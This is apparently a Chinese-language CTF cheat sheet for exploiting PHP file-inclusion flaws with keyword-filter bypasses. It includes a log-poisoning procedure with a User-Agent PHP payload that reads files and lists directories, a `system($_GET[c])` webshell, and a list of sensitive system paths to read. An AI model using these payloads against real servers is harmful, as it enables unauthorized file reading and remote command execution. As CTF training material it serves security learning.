# LFI / 文件包含 + 关键字过滤绕过（含日志投毒 RCE）

## 适用场景
源码形如 `include($_GET['url'])`（include / require / require_once 同理），且存在关键字黑名单（如过滤 `php`、`data` 等）时。

## 判断过滤规则的快速矩阵（一次批量探测，别逐个试）
把候选 payload 一次跑完，观察返回：

| 返回 | 含义 | 动作 |
|---|---|---|
| `error`（5/15 字节） | 命中黑名单 | 换协议/换参数，别重试同协议 |
| 原页面（无变化） | include 失败 / 路径不存在 / 非 PHP 无输出 | 用 file_exists/scandir 在 payload 内判断 |
| `/etc/passwd` 可读 | LFI 可用 | 继续找 flag 或 RCE |

## 绕过层次（按顺序尝试）
1. 大小写：`pHp://filter`
2. 双写：`phphpp://`（若过滤后不递归替换）
3. URL 编码：`%70hp`、二次编码 `%2570hp`
4. 换协议：`data://`、`php://input`、`file://`、`http://`、`zip://`、`phar://`
5. 若 `php` / `data` 都被拦：走「日志投毒 RCE」或「/proc/self/environ 注入」

## 日志投毒 RCE（本题标准解）
前提：nginx `access.log` 可读（`?url=/var/log/nginx/access.log` 能看到日志行）。

1. User-Agent 注入（UA 不在 url 参数，不受过滤）：
```
<?php echo 'M7f3a9_START'; echo 'DF:'.ini_get('disable_functions'); echo 'F:'.@file_get_contents('/flag'); echo 'LS:'; print_r(@scandir('/')); echo 'M7f3a9_END'; exit; ?>
```
2. 请求 `?url=/var/log/nginx/access.log`，只取 `M7f3a9_START` 到 `M7f3a9_END` 之间内容。
3. 若 `file_get_contents` 被 `open_basedir` 限制，再试 `system`/`scandir`/`glob`。
4. 若 `system` 可用，可再注入 `<?php echo 'M8_START'; system($_GET[c]); echo 'M8_END'; exit; ?>` 后用 `?c=cmd` 执行。

## 关键点
- marker 必须高熵（`M7f3a9` 这类），别用 `AAA`/`MK9`——会误匹配日志里的 base64 图片。
- payload 末尾 `exit` 防止 include 继续输出后续日志污染结果。
- 优先 PHP 原生文件函数（`file_get_contents`/`scandir`/`glob`），`system` 可能被 `disable_functions` 禁用。
- 常见可读路径：`/proc/self/cmdline`、`/proc/self/environ`、`/etc/passwd`、`/etc/hostname`、`/var/log/nginx/access.log`。

## 真实案例
ctf.show_web4：过滤 `php`/`data`，日志投毒 RCE 后 `find / -iname "*flag*"` 定位 `/var/www/flag.txt`，`cat` 即得 flag。
